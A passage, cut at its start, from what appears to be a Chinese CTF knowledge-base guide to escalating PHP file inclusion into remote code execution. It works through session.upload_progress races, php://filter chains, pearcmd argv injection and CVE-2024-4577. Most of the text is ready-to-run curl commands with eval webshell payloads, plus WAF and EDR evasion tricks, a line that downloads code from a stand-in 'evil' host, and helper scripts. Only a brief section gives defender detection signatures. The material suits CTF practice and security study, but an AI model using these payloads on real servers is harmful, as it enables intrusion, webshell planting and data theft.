会话数组的键是 `prefix + 字段值`，即 `upload_progress_<你传的值>`：传 `PHP_SESSION_UPLOAD_PROGRESS=ctf`，文件里就是 `upload_progress_ctf|a:5:{...}`。数组结构固定，包含 `start_time`、`content_length`、`bytes_processed`、`done`、`files[0]{field_name,name,tmp_name,error,done,start_time,bytes_processed}`。可控字段是 `name`（浏览器里的文件名）与 `field_name`（表单字段名），payload 就写在这两个位置——`filename="<?=eval($_POST[1]);?>"` 是最常用的形态。

落盘文件是 `sess_<PHPSESSID>`。`use_strict_mode=0`（默认）时，客户端可以**自选** session id：请求头带 `Cookie: PHPSESSID=ctf`，PHP 就直接用 `ctf` 做文件名。`use_strict_mode=1` 时自选 id 会被拒，得先让服务器下发一个。

一次完整的攻击要解决三件事：**写进去、别被清掉、读出来**。

写进去：multipart 请求里，`PHP_SESSION_UPLOAD_PROGRESS` 字段必须排在文件字段**之前**（手册明确要求"hidden field 必须位于 file field 之前"）。违反这个顺序，PHP 读不到触发字段，什么都不会写。

别被清掉：`cleanup=On` 时，PHP 在**整个请求体读完**的那一刻把会话里的进度数据清空。所以窗口是"第一个字节到达 → 请求结束"。把 `Content-Length` 报大（比如 1000000）但只发 1KB，服务器就会挂着等（在 `max_execution_time` 内），窗口被拉长到秒级：

```bash
curl -s -b "PHPSESSID=ctf" \
  -F "PHP_SESSION_UPLOAD_PROGRESS=ctf" \
  -F "f=@/dev/null;filename=<?=eval(\$_POST[1]);?>;type=application/octet-stream" \
  -H "Content-Length: 1000000" \
  --limit-rate 100 "http://t/index.php"
```

`--limit-rate` 让 body 慢慢发，`Content-Length` 让服务端一直读。窗口内另开线程循环 include `sess_ctf`，同时 POST 里带上 `1=system('id');`——因为 include 时 `$_POST` 已解析，`<?=eval($_POST[1]);?>` 会执行。这就是经典的"慢上传 + 快包含"并发模型。

`session.upload_progress.freq`（默认 1）与 `min_freq`（默认 1）控制进度数据重写频率，设得很大时窗口内可能只写了一两次；`freq=1` 时每 1% 或每 1 字节都更新，最稳。

GC 窗口的实际量级要看发行版：`gc_probability/gc_divisor = 1/1000` 意味着请求级 GC 很少触发；Debian/Ubuntu 用 cron 每 30 分钟跑一次 `sessionclean`（读 `session.gc_maxlifetime` 过期），Alpine 的 php-fpm 镜像也有类似脚本。所以**文件活 30 分钟**是常态，真正会立刻吃掉文件的是 `cleanup=On`，不是 GC。另有一个坑：`/tmp` 上的 tmpwatch/systemd-tmpfiles 会按 10 天清理，不影响短时利用。

读出来：`?file=/var/lib/php/sessions/sess_ctf`。三条失败路径分别是：路径不在 `open_basedir` 内（报 `open_basedir restriction in effect`）、`save_path` 是别的目录（读 phpinfo 或试 `/tmp/sess_ctf`）、`upload_progress.enabled=Off`（文件根本不存在，页面正常返回空）。还有一条更隐蔽的：`php.ini` 里把 `session.save_handler` 设成 `redis` 或 `memcached`，此时进度数据仍写文件（因为自定义 handler 不生效），但应用自己的 session 不写——这反而对我们有利，别被 handler 吓退。

从 PHP 8.2.36 / 8.3.37 / 8.4.28 / 8.5.13 / 8.6.0 起，`session.upload_progress.enabled=On` 时**多数 session ini 不能在运行期修改**（`ini_set` 会返回 false）。这条只影响"我们想临时改 `save_path` 或 `cleanup`"的玩法，不影响原生利用路径。

### 时效性：当前版本窗口与失效分层

以下分档按"2026 年还能不能直接复现"给，不按"漏洞是否存在"给。

| 原语 / 条目 | 分档 | 关键版本与年份 | 现状与前置 |
| --- | --- | --- | --- |
| filter chain | 仍然成立 | PHP 8.3/8.4（2024–2025）未改 `php://filter`；生成器 2022 稳定 | 需 iconv；musl/Alpine 精简镜像可能缺码表 |
| pearcmd argv 注入 | 条件可用 | 官方 Docker 镜像仍带 `pearcmd.php`（2024–2025） | 需 `register_argc_argv=On`；`php.ini-production` 为 Off |
| CVE-2024-4577 | 窗口收窄 | 8.3.8 / 8.2.20 / 8.1.29（2024-06-06） | 仅老 XAMPP / 未打补丁的 Windows 镜像 |
| CVE-2012-1823 | 已失效 | 5.4.2 / 5.3.12（2012） | 仅历史题复现环境 |
| CVE-2019-11043 | 已失效 | 7.1.33 / 7.2.24 / 7.3.11（2019-10） | 仅历史题复现环境 |
| session.upload_progress | 仍然成立 | PHP 5.4 引入，8.5（2025）默认 On | `cleanup=On` 仍需慢上传拉窗口 |
| session ini 运行期改写 | 窗口收窄 | 8.2.36 / 8.3.37 / 8.4.28 / 8.5.13 / 8.6.0（2025–2026） | `ini_set` 对多数 session 项失效 |
| 日志投毒 | 条件可用 | 容器化 Apache 默认 combined 格式（2023–） | 需 web 用户对日志有读权限 |
| `/proc/self/environ` | 窗口收窄 | php-fpm 成主流（2020–） | 多数环境读不到 UA，仅在 CGI 下有效 |
| `php://input` | 条件可用 | `allow_url_include` 自 7.4 deprecated（2019），8.x 仍默认 Off | 需配合 `-d` 或已开启的配置 |

判断顺序建议是：**先看版本是否落进窗口，再看配置是否放行，最后才谈 payload**。CTF 里 90% 的"打不通"发生在第二步——`register_argc_argv=Off`、`allow_url_include=Off`、`open_basedir` 不含 session 目录，这三条占了绝大多数。

## 攻击链与解题流程

下面七步按"信息量从高到低、成本从低到高"排。前两步几乎零成本，却能把后面五步里 80% 的无效尝试排除掉；真实比赛里不要跳步，尤其是 Step 2 没做完就直接上链，是最常见的翻车点。

### Step 1：定入口、定拼接形态、定操作系统

**目的**：拿到"include 点是哪个参数、前后缀是什么、目标是什么系统"三件事，这决定了后面所有原语是否成立。前缀拼接存在时 filter chain 与 pearcmd 同时失效，只剩 session 落盘之外的读路径。

**命令**：

```bash
# 报错回显：路径拼接方式与绝对路径一次性暴露
curl -s "http://t/index.php?file=AAAA" | grep -oE "Failed opening[^<]*|include\([^)]*\)"

# 后缀拼接：给带点的名字，看是否被补成 xxx.php.php
curl -s "http://t/index.php?file=index" | head -5

# 系统判定：Server 头 + 报错里的盘符/分隔符
curl -si "http://t/" | grep -i "^server:"
```

**失败分支**：报错被 `display_errors=Off` 关掉时，页面是空白，此时用 `?file=/etc/passwd` 与 `?file=NOPE` 的响应长度差异做盲判；若两者一样长，说明 include 被 `@` 抑制或走了缓存，改用 `php://filter/convert.base64-encode/resource=index.php` 直接读源码，从源码里看拼接代码。

### Step 2：把配置清单一次性拿全

**目的**：确定 `allow_url_include`、`allow_url_fopen`、`register_argc_argv`、`session.save_path`、`session.upload_progress.enabled`、`open_basedir`、`disable_functions` 七个值。这七个值直接对应四条原语的开关，拿不到就等于盲打。

**命令**：

```bash
# 有 phpinfo 就直接抓全量
curl -s "http://t/phpinfo.php" -o /tmp/pi.html && grep -oE "allow_url_include[^<]*|register_argc_argv[^<]*|open_basedir[^<]*" /tmp/pi.html

# 没有 phpinfo：用 filter chain 反查（read 模式，链很短，不依赖 payload）
curl -s "http://t/index.php?file=php://filter/convert.base64-encode/resource=index.php" | head -c 4000
```

**失败分支**：`phpinfo` 不存在且源码读不出来时，用报错页的 `System`/`Loaded Configuration File` 行推断；再不行就按默认值假设（`allow_url_include=Off`、`allow_url_fopen=On`、`register_argc_argv=On`（无 ini 的 Docker）、`save_path=/tmp`），每条假设都用一次最小请求验证，不要连续假设两次。

### Step 3：filter chain 先手

**目的**：一次 include 直接执行 PHP，不写文件、不依赖 session、不受 `allow_url_include` 限制，是性价比最高的路径。

**命令**：

```bash
# 生成链（本地留一份生成器），从 stdin 读 payload
python3 php_filter_chain_generator.py --chain '<?=eval($_POST[1]);?>'

# 把链塞进 include 参数；注意 URL 里不要出现裸空格与裸 +
curl -s "http://t/index.php?file=$(python3 php_filter_chain_generator.py --chain '<?=eval($_POST[1]);?>' | tail -1)" \
     -d "1=system('id');"
```

**失败分支**：返回 414 说明链超了请求行预算（见长度预算表），把 payload 压到 21 字节以内或改走 POST 传链；返回空白且日志里有 `Unknown filter` 说明目标缺 iconv 码表，用二分法定位缺失的 `conversions` 项后改用短链或换 pearcmd；返回 `failed to open stream: operation failed` 通常是 `php://` 被 `disable_functions` 之外的 `open_basedir` 规则拦住，或目标根本不是 PHP。

### Step 4：pearcmd 落文件

**目的**：当 filter chain 被 WAF 拦掉 `.`/`|`，或 payload 必须较长（比如要写一个完整的一句话），改用 pear 自己写文件，代价是多一次 include。

**命令**：

```bash
# 第一次：写 /tmp/x.php。+ 必须保持字面量（argv 分隔符），& 也必须保持字面量
curl -s "http://t/index.php?+config-create+/&file=/usr/local/lib/php/pearcmd.php&/<?=eval(\$_POST[1]);?>+/tmp/x.php"

# 第二次：执行
curl -s "http://t/index.php?file=/tmp/x.php" -d "1=id"
```

注意别用 `curl -G --data-urlencode` 拼这条 URL：它会把 `+` 编码成 `%2B`、把 `&` 编码进值里，argv 切分直接散架。**线上打点时手写原始 URL**，让 `+` 以字面量出现在 query 里；如果必须用脚本，就按 `pearcmd_url.py` 的方式只编码 payload 段、保留分隔符。

**失败分支**：页面只输出 pear 用法文本 → `register_argc_argv=Off`，转 filter chain 或 session；`Failed opening '/usr/local/lib/php/pearcmd.php'` → 路径不对，逐个试 `/usr/share/php/pearcmd.php`、`/usr/share/pear/pearcmd.php`、`C:\php\pear\pearcmd.php`；`pear: cannot write to /tmp/x.php` → 目标目录不可写或被 `open_basedir` 拦，换 `/dev/shm`、`/var/tmp`、web 根下的 `uploads/`。

### Step 5：Windows CGI 分支（CVE-2024-4577）

**目的**：目标在 Windows 上跑 php-cgi 且版本未打补丁时，直接用命令行参数注入执行任意代码，无需任何文件读写与 LFI 点。

**命令**：

```bash
curl -s "http://t/index.php?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  --data-binary '<?php system("whoami");?>'
```

**失败分支**：页面正常渲染说明注入未生效——先确认代码页（`Server` 头 + 系统语言特征），再试 `%C2%AD`（UTF-8 的 U+00AD）与 `%AD%AD`；返回 500 且报 `Failed to open stream` 说明 `auto_prepend_file` 指向的流打不开，改指向一个已知存在的本地 PHP 文件验证注入本身是否成功；`php://input` 被禁用时（`enable_post_data_reading=Off`）改用 `auto_prepend_file=/var/www/html/index.php` 只验证执行性。

### Step 6：session.upload_progress 时序

**目的**：目标既没有上传落地能力、filter chain 又被拦时，用 PHP 自己的 session 模块把 payload 写进 `sess_<sid>`，再用 LFI 包含。

**命令**：

```bash
# 窗口内慢上传（后台）
curl -s -b "PHPSESSID=ctf" \
  -F "PHP_SESSION_UPLOAD_PROGRESS=ctf" \
  -F 'f=@/dev/null;filename=<?=eval($_POST[1]);?>' \
  -H "Content-Length: 1000000" --limit-rate 100 "http://t/index.php" &

# 并发打包含（前台，20 次足够）
for i in $(seq 1 20); do
  curl -s -b "PHPSESSID=ctf" "http://t/index.php?file=/var/lib/php/sessions/sess_ctf" -d "1=id"
done
```

**失败分支**：包含结果是空 → `save_path` 不对（试 `/tmp/sess_ctf`）或 `upload_progress.enabled=Off`；包含报 `open_basedir restriction in effect` → session 目录不在 basedir 内，只能换原语；文件存在但内容已被清空 → `cleanup=On` 且慢上传提前结束，加大 `Content-Length` 并降低 `--limit-rate`；`use_strict_mode=1` 时自选 sid 被拒，先访问一次首页拿服务器下发的 `PHPSESSID` 再用。

### Step 7：验证与收口

**目的**：确认拿到的执行面是"持久可控"的，而不是一次性的输出回显，避免题目重启或多进程环境里反复掉线。

**命令**：

```bash
# 验证身份、权限、禁函数
curl -s "http://t/index.php?file=/tmp/x.php" -d "1=id;uname -a;php -r 'echo 1;'"
curl -s "http://t/index.php?file=/tmp/x.php" -d "1=var_dump(ini_get('disable_functions'));"

# 定位 flag 与可写目录
curl -s "http://t/index.php?file=/tmp/x.php" -d "1=system('ls -la /;ls -la /flag* /var/www 2>&1');"
```

**失败分支**：命令有回显但 `system` 类函数被禁 → 改 `<?=include$_GET[0]?>` 二次包含或 `scandir`/`file_get_contents`/`glob` 组合；写文件成功但 include 执行不了 → 检查文件扩展名与 `open_basedir`；一切正常但 flag 不在预期位置 → 用 `find / -name "*flag*" 2>/dev/null` 并检查 `/proc/1/environ`。

## 常见变体与绕过

- **wrapper 大小写混写**：`php://filter` 的 scheme 解析对大小写不敏感，`pHp://FiLtEr/...` 能通过只匹配小写 `php://filter` 的规则；但**过滤器名是大小写敏感的**，`Convert.Base64-Encode` 会报 `Unknown filter`，所以 `convert.` 部分不能改。
- **显式 `read=` 形式**：`php://filter/read=convert.base64-encode/resource=...` 与省略 `read=` 等价，但字节形态不同，能绕过"匹配 `php://filter/convert`"的正则；对应还有 `write=` 只用于写入场景。
- **URL 编码穿 WAF**：`php%3A%2F%2Ffilter`、`convert%2Ebase64-encode`；PHP 在定位 wrapper 前不做 URL 解码，但 query 参数**由 SAPI 解码后**才进 `$_GET`，所以 `%3A` 在参数值里会被还原——这一层是否有效取决于 WAF 与 PHP 的先后顺序，值得实测。
- **`php://temp` 后缀对抗追加**：`/resource=php://temp/x.php` 让 `include($f.'.php')` 拼接后仍解析成 temp 流；同理可用 `php://temp/../x.php` 制造更"像路径"的形态。
- **只读降级（无 RCE 时）**：把链砍成 `php://filter/convert.base64-encode/resource=/etc/nginx/nginx.conf`，直接读源码/配置，常常比硬打 RCE 更快拿到 flag（配置文件里可能就有密钥或数据库口令）。
- **pearcmd 的 `download` 子命令**：`+download+http://evil/x.php+--to+/tmp/y.php` 在 `allow_url_fopen=On` 时可用，绕过 `config-create` 对模板内容的限制；`install` 需要网络与 channel 配置，成功率低。
- **pearcmd 的 `run-tests` 与 `list`**：`+list+` 无副作用，用来确认 pear 活着、拿已安装包名推断镜像；`run-tests` 在新版 PEAR 里已被移除或改名，只在老镜像有效。
- **`data://` 直通**：`allow_url_include=On` 时 `data://text/plain;base64,PD89ZXZhbCgkX1BPU1RbMV0pOz8+` 一步到位，链长是最短的；被关时不要浪费时间。
- **`php://input` + `.user.ini`**：`allow_url_include=On` 时可 `include 'php://input'`；若同时能上传 `.user.ini` 并控制 `user_ini.filename`，可用 `auto_prepend_file=php://input` 持久化。
- **日志投毒**：把 `<?=eval($_POST[1]);?>` 写进 UA 或 Referer，再 include `/var/log/apache2/access.log`、`/var/log/httpd/access_log`、`/usr/local/apache/logs/access.log`、nginx 的 `/var/log/nginx/access.log`、XAMPP 的 `\xampp\apache\logs\access.log`；关键在于 web 用户对日志有读权限，且日志不被轮转成空文件。
- **`/proc/self/environ`**：CGI/SuExec 形态下 UA 会进环境变量，php-fpm 下通常是 master 的环境（不含 UA），所以这条在容器时代基本失效，失败特征是读到一堆固定 `PATH=`。
- **临时文件竞争**：`upload_tmp_dir` 默认 `/tmp`，上传时文件名为 `php` + 6 位随机（Linux）或 `php*.tmp`（Windows）。拿到上传接口后并发 include 爆破名字；更优雅的做法是用 `session.upload_progress` 的 `files[0].tmp_name` **直接读出临时文件名**，把盲爆变成定向包含。
- **链套链**：`php://filter/.../resource=php://filter/...` 双层包装，外层负责构造内层需要的字符集，用于对抗只检查单层 wrapper 的规则；代价是长度翻倍，只在各段都很短时值得。
- **禁用函数下的替代执行**：`system`/`exec`/`shell_exec` 全禁时，用 `<?=include$_GET[0]?>` 二次包含（`data://` 或 `/tmp` 里的文件）绕过对函数名的过滤；或用 `preg_replace('/.*/e', ...)`（PHP 7 已移除，仅历史题）。

## 工具与脚本模板

- **php_filter_chain_generator**（synacktiv）：`python3 php_filter_chain_generator.py --chain '<?=...?>'` 输出完整链；`--rawbase64` 保留中间 base64 便于调试；源码里那张 `conversions` 字典就是本文所有长度数字的来源。
- **PHP_INCLUDE_TO_SHELL_CHAR_DICT**（wupco）：把 PEAR/字符集生成结果预计算成字典，按 payload 反查现成链，避免现场跑生成器；适合网络受限的赛场。
- **`php -r` 本地验证**：`php -r 'echo file_get_contents("php://filter/.../resource=php://temp");'` 用来验证链的中间态，比打远程快一个数量级。
- **`curl -G --data-urlencode`**：构造 pearcmd 这类必须保留字面 `+` 的 URL 时的反面教材，正确做法是手写 query 或先用 `--data-raw` 精确控制。
- **vulhub**：`vulhub/php/CVE-2024-4577` 提供可直接起的环境，用来验证代码页与 `%AD` 行为，省去装 Windows 的时间。
- **`php --ri iconv` / `php -m`**：确认目标（或同镜像的本地副本）有没有 iconv 与具体码表，比线上试错快。
- **`strace -f -e trace=openat php ...`**：本地复现时看 session 文件到底写到了哪个路径，解决 `save_path` 猜错的问题。
- **`tcpdump`/日志核对**：确认发出的 URL 里 `+` 没有被客户端改写，pearcmd 失败有一半是客户端编码问题。
- **`sessionclean` / `php-fpm` 定时任务**：读目标发行版的 cron（`/etc/cron.d/php`）估算 session 文件存活时间，决定并发强度。
- **`base64 -w0` 与 `xxd -r -p`**：手工验证 base64 往返，排查"解出来是反转的"这类顺序错误。
- **`curl --limit-rate` + `Content-Length` 放大**：session 窗口的标准拉长手法，配合 `xargs -P 20` 做并发包含。
- **Burp 的 `Repeater` 分组发包**：pearcmd 与 session 都需要"两次/多次请求共享状态"，Burp 的 parallel send 比脚本更适合快速试错。

### 长度预算计算脚本

下面这个脚本只做算术：给定目标 PHP 代码，按生成器的逐字符长度表算出链长、每字节当量，并判断能否塞进 4k/8k 请求行。不联网、不写文件。

```python
#!/usr/bin/env python3
"""chain_budget.py —— php://filter chain 长度预算计算器（只读）。

用法：
    python3 chain_budget.py '<?=eval($_POST[1]);?>'
    python3 chain_budget.py '<?=`id`;?>' --budget 8190
"""
import base64
import sys

# 生成器 conversions 表中每个 base64 字符对应字符组的字节数（已含分隔符 |）
TABLE = (
    "+:95,/:109,0:108,1:113,2:116,3:115,4:96,5:110,6:111,7:105,8:52,9:63,"
    "=:0,A:60,B:52,C:31,D:92,E:65,F:114,G:56,H:64,I:89,J:55,K:55,L:107,"
    "M:113,N:52,O:95,P:108,Q:115,R:104,S:79,T:118,U:56,V:77,W:83,X:52,"
    "Y:90,Z:87,a:109,b:111,c:50,d:79,e:111,f:65,g:107,h:117,i:88,j:103,"
    "k:47,l:118,m:113,n:115,o:111,p:93,q:105,r:113,s:52,t:52,u:49,v:115,"
    "w:49,x:57,y:51,z:52"
)
COST = {c: int(n) for c, n in (item.split(":") for item in TABLE.split(","))}

HEAD = ("php://filter/convert.iconv.UTF8.CSISO2022KR|"
        "convert.base64-encode|convert.iconv.UTF8.UTF7|")
TAIL = ("convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|"
        "convert.base64-decode/resource=php://temp")
FIXED = len(HEAD) + len(TAIL)

# 常用请求行上限：Apache LimitRequestLine / nginx 单 buffer / 反向代理
BUDGETS = {"apache": 8190, "nginx": 8192, "proxy4k": 4096, "iis": 2048}


def analyze(payload: bytes) -> dict:
    b64 = base64.b64encode(payload).decode()
    body = sum(COST[c] for c in b64)          # 每个字符的字符组长度之和
    total = FIXED + body
    return {
        "payload_bytes": len(payload),
        "b64": b64,
        "b64_len": len(b64),
        "chain_len": total,
        "per_byte": round(total / len(payload), 2) if payload else 0.0,
    }


def main() -> int:
    if len(sys.argv) < 2:
        print(__doc__)
        return 1
    payload = sys.argv[1].encode()
    info = analyze(payload)
    print(f"payload      : {info['payload_bytes']} B")
    print(f"base64       : {info['b64']}  ({info['b64_len']} chars)")
    print(f"chain length : {info['chain_len']} chars")
    print(f"per byte     : {info['per_byte']}  (均值模型 114.5, 上界 124)")

    budget = int(sys.argv[3]) if len(sys.argv) > 3 and sys.argv[2] == "--budget" else None
    limits = {"指定": budget} if budget else BUDGETS
    for name, limit in limits.items():
        # 预留 60 字节给方法、路径、版本号与其它 header
        room = limit - 60 - FIXED
        max_bytes = int(room / 124) if room > 0 else 0
        verdict = "OK" if info["chain_len"] + 60 <= limit else "OVER"
        print(f"[{name:8s}] limit={limit:5d} verdict={verdict} max_payload≈{max_bytes} B")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
```

### pearcmd URL 构造函数

第二个脚本把 pearcmd 的 URL 拼装与 argv 切分模拟放在一起，用来在本地确认"发给服务端的那串字面量"到底会被切成什么。同样只读。

```python
#!/usr/bin/env python3
"""pearcmd_url.py —— 构造 pearcmd argv 注入 URL 并模拟 PHP 的切分（只读）。

用法：
    python3 pearcmd_url.py '/usr/local/lib/php/pearcmd.php' '/tmp/x.php' '<?=eval($_POST[1]);?>'
"""
import sys
from urllib.parse import unquote


def build(pearcmd: str, target: str, payload: str) -> str:
    """按字面 + 切分的语义拼 URL：+ 是分隔符，%2B 是参数内的加号。"""
    root = f"/&file={pearcmd}&/{payload}"
    return f"?+config-create+{root}+{target}"


def php_argv(query: str):
    """模拟 php_build_argv()：先按字面 + 切分，再逐段 url_decode。"""
    return [unquote(seg) for seg in query.lstrip("?").split("+")]


def main() -> int:
    if len(sys.argv) < 4:
        print(__doc__)
        return 1
    pearcmd, target, payload = sys.argv[1], sys.argv[2], sys.argv[3]
    query = build(pearcmd, target, payload)
    argv = php_argv(query)
    print("query  :", query)
    print("length :", len(query), "chars")
    for i, arg in enumerate(argv):
        print(f"argv[{i}] = {arg!r}")
    if len(argv) < 4 or argv[1] != "config-create":
        print("!! argv 切分不符合预期：检查 payload 里是否有裸 + 或裸 &")
        return 2
    if "&file=" in argv[2]:
        print("OK: file 参数被夹带在 root 里，pearcmd 写入时不会转义")
    print("提示: 整串直接放进 URL 时不要再 urlencode，否则 + 会变成 %2B")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
```

## 易错点与验证

| 现象 | 原因 | 验证方法 |
| --- | --- | --- |
| 链发出后页面空白，日志无报错 | include 前面拼了固定目录，wrapper 未生效 | 报错页看完整路径前缀；`?file=php://filter/...` 单独请求一次对比 |
| `Unknown filter "convert.iconv.XXX"` | 目标 iconv 缺该码表（musl / 精简镜像） | `php -m` 看 iconv；把链二分，定位第一个缺失项 |
| 414 / `Request-URI Too Long` | 链超出请求行上限 | `len(url)` 与 8190 对比；改用 POST 传参 |
| 页面出现 `Usage: pear [options]` | `register_argc_argv=Off`，argv 未构造 | 找 `Warning: Undefined array key "argv"`；再看 `php -i` |
| pear 写了文件但内容没有 payload | `&` 在 root 里被服务端提前截断，或客户端把 `+` 编码了 | 读回 `/tmp/x.php` 内容；抓包看实际发送的 query |
| 4577 请求返回正常页面 | 代码页不是 936/950/932，best-fit 不成立 | 试 `%C2%AD`；看系统区域设置或 `Server` 头 |
| `sess_ctf` 不存在 | `save_path` 不是默认值，或 `upload_progress.enabled=Off` | 读 phpinfo 的 `session.save_path`；试 `/tmp/sess_ctf` |
| `sess_` 存在但内容已空 | `cleanup=On` 且请求体已读完 | 加大 `Content-Length`、降低 `--limit-rate` 重试 |
| include sess 报 `open_basedir restriction` | basedir 不含 session 目录 | phpinfo 的 `open_basedir`；换日志投毒等别的落点 |
| base64 解出来是反转或乱码 | 迭代顺序写反，或 `=` 未清导致提前截断 | 用 `--rawbase64` 比对中间态；检查 `reversed(B)` |
| `<?` 之后的内容被当成新参数 | URL 里的 `?` 未编码，被当成 query 分隔符 | 抓包看 Raw 请求行；`?` 编码为 `%3F` |
| 反引号执行无回显 | `disable_functions` 含 `shell_exec`，或 stdout 未回显 | `var_dump(ini_get('disable_functions'))`；改 `echo \`id\`` |

## 进阶方向

- **链的工程化**：把 `conversions` 表按"代价 / 字符集可用性"重排，生成多套链（贵但兼容、便宜但挑环境），做成字典在赛场上直接查表。参考 wupco 的字符字典思路。
- **对抗检测**：主机侧 EDR/AV 会匹配 `convert.iconv` 的特征串，把链拆成多段 `resource=` 嵌套或换用 `string.*` 过滤器混入，能降低静态命中率。
- **与其它 wrapper 组合**：`compress.zlib://` 与 `phar://` 可以在链前后再套一层，前者改变字节流、后者触发反序列化；`phar://` 需要能控制文件内容，与本文的反向场景互补，详见 [web-php-tricks.md](knowledge/web-php-tricks.md)。
- **PHP 版本演进**：8.4/8.5 对 session ini 的收紧（见时效性表）意味着"运行期改 `save_path`"的玩法在退场；关注 `allow_url_include` 的 deprecation 走向与 `enable_post_data_reading` 的默认值变化。
- **FPM 侧的同类问题**：CVE-2019-11043 走的是 `PATH_INFO` 越界写 ini，思路上与 4577 的"把查询串当命令行"同源，`php-fpm` 的 `fastcgi_split_path_info` 配置错误在 CTF 里仍偶尔出现，见 [web-php-cgi-cve-2024-4577.md](knowledge/web-php-cgi-cve-2024-4577.md) 的历史题部分。
- **检测视角**：从防守方看，filter chain 的日志特征是"超长 query + 大量 `convert.iconv`"，pearcmd 是"query 里出现 `+` 与 `pearcmd`"，session 是"同一 IP 短时间大量 `sess_` 包含"。把这些特征写成规则，比逐条打补丁有效。

## 参考来源

1. [synacktiv/php_filter_chain_generator](https://github.com/synacktiv/php_filter_chain_generator) —— 链生成器与 `conversions` 表，本文长度数据的唯一来源（访问于 2026-12-14）。
2. [生成器源码](https://raw.githubusercontent.com/synacktiv/php_filter_chain_generator/main/php_filter_chain_generator.py) —— 链的拼接结构、`--chain` 与 `--rawbase64` 参数实现（访问于 2026-12-14）。
3. [PHP 手册：可用过滤器列表](https://www.php.net/manual/en/filters.convert.php) —— `convert.*` 与 `string.*` 过滤器的官方语义（访问于 2026-12-14）。
4. [PHP 手册：php:// 系列 wrapper](https://www.php.net/manual/en/wrappers.php.php) —— `php://filter`、`php://temp`、`php://input` 的行为与限制（访问于 2026-12-14）。
5. [PHP 手册：session.upload-progress](https://www.php.net/manual/en/session.upload-progress.php) —— 进度键、数组结构、cleanup 语义、隐藏字段顺序要求（访问于 2026-12-14）。
6. [PHP 手册：session 配置项](https://www.php.net/manual/en/session.configuration.php) —— `save_path`、`gc_maxlifetime`、`use_strict_mode` 的默认值（访问于 2026-12-14）。
7. [PHP 手册：php.ini 核心配置](https://www.php.net/manual/en/ini.core.php) —— `allow_url_include`、`register_argc_argv`、`open_basedir`（访问于 2026-12-14）。
8. [NVD：CVE-2024-4577](https://nvd.nist.gov/vuln/detail/CVE-2024-4577) —— 影响版本区间与修复版本（访问于 2026-12-14）。
9. [HackTricks：LFI2RCE via PHP filters](https://hacktricks.wiki/en/pentesting-web/file-inclusion/lfi2rce-via-php-filters.html) —— 逐字符构造的机制解释与 64 项表的推导方法（访问于 2026-12-14）。
10. [PHP 手册：CGI/SAPI 安全](https://www.php.net/manual/en/security.cgi-bin.php) —— `cgi.force_redirect` 与查询串进 argv 的历史背景（访问于 2026-12-14）。
